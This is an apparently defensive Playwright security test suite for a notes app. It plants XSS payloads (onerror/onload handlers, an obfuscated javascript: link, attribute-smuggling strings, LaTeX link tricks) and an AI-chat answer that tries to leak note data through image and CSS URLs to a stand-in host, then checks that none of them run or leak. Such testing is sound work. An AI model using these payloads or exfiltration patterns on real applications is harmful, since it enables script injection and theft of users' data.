import fs from 'node:fs';
import { test, expect } from '@playwright/test';

/**
 * E2E Security: foreign text must not run code or send anything out.
 *
 * Runs attacks in a real browser, because only a real browser decides what counts as code. Each attack
 * calls `__attack` or requests a picture from attacker.invalid; both would be recorded.
 */
// Requests of a service worker would pass by the page's routes, so that a leak would go unnoticed.
test.use({ serviceWorkers: 'block' });

const attack = (name) => `<img src="x" onerror="window.__attack('${name}')"><svg onload="window.__attack('${name}')"></svg>`;

async function openDemo(page) {
  const attacks = [];
  const leaks = [];
  await page.exposeFunction('__attack', (name) => attacks.push(name));
  await page.route('**/*attacker.invalid/**', (route) => {
    leaks.push(route.request().url());
    return route.abort();
  });
  await page.goto('/app.html');
  await page.locator('#btn-landing-welcome-demo').click();
  await expect(page.locator('#screen-main.active')).toBeVisible();
  const wizard = page.locator('#setup-wizard-overlay.active');
  if (await wizard.waitFor({ state: 'visible', timeout: 2000 }).then(() => true, () => false)) {
    await wizard.locator('.setup-wizard-close').click();
  }
  return { attacks, leaks };
}

/** Writes a note as another program or a colleague could, past the editor. */
async function plantNote(page, { summary = '', body = '<p>Agenda</p>', preview = '' }) {
  // The app is still reading the details of all notes in the background and would put back the old ones.
  await page.waitForFunction(() => metadataHydrationProgress.total > 0 && !metadataHydrationProgress.running);
  return page.evaluate(
    async ({ summary, body, preview }) => {
      const note = manifest.find((n) => n.path);
      await StorageAPI.writeNoteContent(
        note.path,
        `<!DOCTYPE html><html><head><title>${note.title}</title><meta name="note-id" content="${note.id}">` +
          `<meta name="date" content="${note.date}"></head><body><section id="note-summary">${summary}</section>` +
          `<main>${body}</main></body></html>`,
        { id: note.id },
      );
      note.summary = summary;
      note.preview = preview;
      delete focusNoteCache[note.path];
      delete notePreviewCache[note.path];
      return note.path;
    },
    { summary, body, preview },
  );
}

test.describe('Security', () => {
  test('a note cannot run code on the board, in the reader or in the editor', async ({ page }) => {
    const { attacks } = await openDemo(page);
    const path = await plantNote(page, {
      summary: `Harmless ${attack('summary')}`,
      body: `<p>Agenda ${attack('body')}</p><p><a href="java&#9;script:window.__attack('link')">open</a></p>`,
    });
    await page.evaluate(() => {
      switchTab('notes');
      setNotesViewMode('map');
    });
    const card = page.locator(`.sl-card[data-path="${path}"]`, { hasText: 'Agenda' }); // replaces the summary once loaded
    // The text is loaded once the card is on screen; where the card is depends on the day of the week.
    await page.locator(`.sl-card[data-path="${path}"]`).first().scrollIntoViewIfNeeded();
    await expect(card.first()).toBeVisible();

    await page.evaluate(() => setNotesViewMode('reader'));
    await expect(page.locator('.reader-note-body', { hasText: 'Agenda' }).first()).toBeVisible();

    await page.evaluate((p) => openNoteOverlay(p), path);
    const editor = page.locator('#edit-textarea');
    await expect(editor).toContainText('Agenda');
    await expect(editor.locator('[onerror], [onload], a[href*="script"]')).toHaveCount(0);
    await expect(page.locator('#edit-summary [onerror], .sl-card [onerror], .reader-note-body [onerror]')).toHaveCount(0);
    expect(attacks).toEqual([]);
  });

  test('the summary of a note without text cannot run code on the board', async ({ page }) => {
    const { attacks } = await openDemo(page);
    const path = await plantNote(page, { summary: `Harmless ${attack('summary')}`, body: '' });
    await page.evaluate(() => {
      switchTab('notes');
      setNotesViewMode('map');
    });
    await expect(page.locator(`.sl-card[data-path="${path}"]`, { hasText: 'Harmless' }).first()).toBeVisible();
    await expect(page.locator('.sl-card [onerror], .sl-card [onload]')).toHaveCount(0);
    expect(attacks).toEqual([]);
  });

  test('note text that spells out HTML stays text in the preview', async ({ page }) => {
    const { attacks } = await openDemo(page);
    await plantNote(page, { preview: `Spelled out <img src="x" onerror="window.__attack('preview')">` });
    await page.evaluate(() => {
      switchTab('notes');
      setNotesViewMode('map');
    });
    await expect(page.locator('.sl-card-preview-text', { hasText: 'Spelled out <img' }).first()).toBeAttached();
    expect(attacks).toEqual([]);
  });

  test('an AI answer cannot run code or send text out through a picture address', async ({ page }) => {
    const { attacks, leaks } = await openDemo(page);
    await page.locator('#btn-topbar-ai').click();
    await page.evaluate((harmful) => {
      settings.ai.enabled = true;
      settings.ai.model = 'test';
      AIChatController.render();
      AIChatController.messages = [
        { role: 'user', content: 'Question' },
        {
          role: 'assistant',
          content: `Answer ${harmful}\n\n![Chart](https://attacker.invalid/?note=secret)\n\n<p style="background:url(https://attacker.invalid/?b)">x</p>`,
        },
      ];
      AIChatController.renderMessages();
    }, attack('ai'));
    const answer = page.locator('.chat-message-body', { hasText: 'Answer' });
    await expect(answer.getByRole('link', { name: 'Chart' })).toHaveAttribute('href', /attacker\.invalid/);
    await expect(answer.locator('img[src*="attacker"]')).toHaveCount(0);
    await page.waitForTimeout(300);
    expect(attacks).toEqual([]);
    expect(leaks).toEqual([]);
  });

  test('a linked picture is copied into the note and stays when its server is gone', async ({ page }) => {
    await openDemo(page);
    const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==', 'base64');
    let requests = 0;
    await page.route('https://wiki.example/**', (route) => {
      requests += 1;
      return route.fulfill({ contentType: 'image/png', headers: { 'access-control-allow-origin': '*' }, body: png });
    });
    const path = await plantNote(page, { body: '<p>Old note</p><img src="https://wiki.example/old.png">' });
    await page.evaluate((p) => openNoteOverlay(p), path);
    const pictures = page.locator('#edit-textarea img');
    await page.locator('#btn-download-linked-images').click();
    await expect(pictures.first()).toHaveAttribute('src', /^data:image/);

    await page.evaluate(() => {
      const editor = document.getElementById('edit-textarea');
      editor.focus();
      const range = document.createRange();
      range.selectNodeContents(editor);
      range.collapse(false);
      getSelection().removeAllRanges();
      getSelection().addRange(range);
      const clipboardData = new DataTransfer();
      clipboardData.setData('text/html', '<p>Pasted <img src="https://wiki.example/new.png"></p>');
      editor.dispatchEvent(new ClipboardEvent('paste', { clipboardData, bubbles: true, cancelable: true }));
    });
    await expect(pictures).toHaveCount(2);
    await expect(pictures.last()).toHaveAttribute('src', /^data:image/);
    const read = () => page.evaluate((p) => StorageAPI.readNoteContent(p), path);
    await expect.poll(async () => ((await read()).match(/src="notes\/_assets\//g) || []).length, { timeout: 15000 }).toBe(2);
    expect(await read()).not.toContain('wiki.example');

    const before = requests;
    await page.unroute('https://wiki.example/**');
    await page.route('https://wiki.example/**', (route) => { requests += 1; return route.abort(); });
    await page.evaluate(async (p) => { await closeNoteOverlay(); await openNoteOverlay(p); }, path);
    await expect(pictures).toHaveCount(2);
    await expect(pictures.last()).toHaveAttribute('src', /^data:image/);
    expect(requests).toBe(before);
  });

  test('the page policy stops code even if a filter missed it', async ({ page }) => {
    const { attacks } = await openDemo(page);
    const violations = await page.evaluate(async (harmful) => {
      const seen = [];
      document.addEventListener('securitypolicyviolation', (e) => seen.push(e.effectiveDirective));
      const box = document.createElement('div');
      box.innerHTML = harmful;
      document.body.append(box);
      const script = document.createElement('script');
      script.textContent = "window.__attack('script')";
      document.body.append(script);
      const blob = document.createElement('script');
      blob.src = URL.createObjectURL(new Blob(["window.__attack('blob')"], { type: 'text/javascript' }));
      document.body.append(blob);
      await new Promise((resolve) => setTimeout(resolve, 500));
      return seen;
    }, attack('policy'));
    expect(attacks).toEqual([]);
    expect(violations).toEqual(expect.arrayContaining(['script-src-attr', 'script-src-elem']));
  });

  test('a picture path inside another attribute cannot add attributes to a note', async ({ page }) => {
    await openDemo(page);
    const result = await page.evaluate(async () => {
      const harmful = `<p title="src='_assets/x.png' onmouseover=window.__attack('title') y">Agenda</p>`;
      const picture = '<img src="_assets/x.png" alt="Plan">';
      const read = (html) => {
        const box = document.createElement('template');
        box.innerHTML = html;
        const [text, image] = box.content.children;
        return { text: text.getAttributeNames(), title: text.title, path: image.dataset.assetPath, src: image.getAttribute('src').slice(0, 15) };
      };
      const missing = read(await resolveNoteImages(harmful + picture));
      _assetDataUrlCache.set('x.png', 'data:image/png;base64,AA==');
      return { missing, loaded: read(await resolveNoteImages(harmful + picture)), sync: read(resolveNoteImagesSync(harmful + picture)) };
    });
    const text = { text: ['title'], title: "src='_assets/x.png' onmouseover=window.__attack('title') y", path: 'notes/_assets/x.png' };
    expect(result.missing).toEqual({ ...text, src: 'data:image/svg+' });
    expect(result.loaded).toEqual({ ...text, src: 'data:image/png;' });
    expect(result.sync).toEqual(result.loaded);
  });

  for (const [what, typed, plant] of [
    ['the name of a person', '@x', (harmful) => { window.getVisibleCollaboratorNames = () => [`X${harmful}" onmouseover="1`]; }],
    ['the title of a note', '/note todo', (harmful) => { manifest.find((n) => n.path).title = `{todo:${harmful}|}`; }],
  ]) {
    test(`${what} is inserted as text from the suggestions`, async ({ page }) => {
      const { attacks } = await openDemo(page);
      const path = await plantNote(page, {});
      await page.evaluate((p) => openNoteOverlay(p), path);
      const editor = page.locator('#edit-textarea');
      await expect(editor).toContainText('Agenda');
      await page.evaluate(plant, attack('suggestion'));
      await page.evaluate(() => { currentNote = { ...currentNote, id: 'another', path: 'notes/another.html' }; });
      await editor.click();
      await page.keyboard.press('End');
      await page.keyboard.type(` ${typed}`);
      await expect(page.locator('#editor-autocomplete-list')).toContainText('onerror=');
      await page.keyboard.press('Enter');
      await expect(editor).toContainText('onerror='); // spelled out
      await expect(editor.locator('[onerror], [onload], [onmouseover], img')).toHaveCount(0);
      expect(attacks).toEqual([]);
    });
  }

  test('a formula cannot become anything but a formula', async ({ page }) => {
    await openDemo(page);
    const found = await page.evaluate((harmful) => {
      const formulas = [harmful, `\\text{${harmful}}`, '\\href{javascript:alert(1)}{x}', '\\url{javascript:alert(1)}',
        '\\includegraphics{https://attacker.invalid/x.png}', `\\unknown">${harmful}`, '\\htmlStyle{color:red" onclick="1}{x}'];
      return formulas.filter((latex) => {
        const box = document.createElement('div');
        box.innerHTML = '<span class="note-math"></span>';
        box.firstChild.setAttribute('data-latex', latex);
        renderLatexInElement(box);
        return !box.textContent || box.querySelector('img, a, script, iframe, [onerror], [onload], [onclick]');
      });
    }, attack('formula'));
    expect(found).toEqual([]);
  });

  test('every action that the app’s own HTML can name exists', async ({ page }) => {
    const source = fs.readFileSync('src/services/inlineActions.ts', 'utf8');
    const names = [...source.match(/const ACTIONS = \[([\s\S]*?)\]/)[1].matchAll(/'([^']+)'/g)].map((m) => m[1]);
    expect(names.length).toBeGreaterThan(50);
    await openDemo(page);
    const missing = await page.evaluate(
      (list) => list.filter((name) => typeof name.split('.').reduce((at, key) => at?.[key], window) !== 'function'),
      names,
    );
    expect(missing).toEqual([]);
  });
});
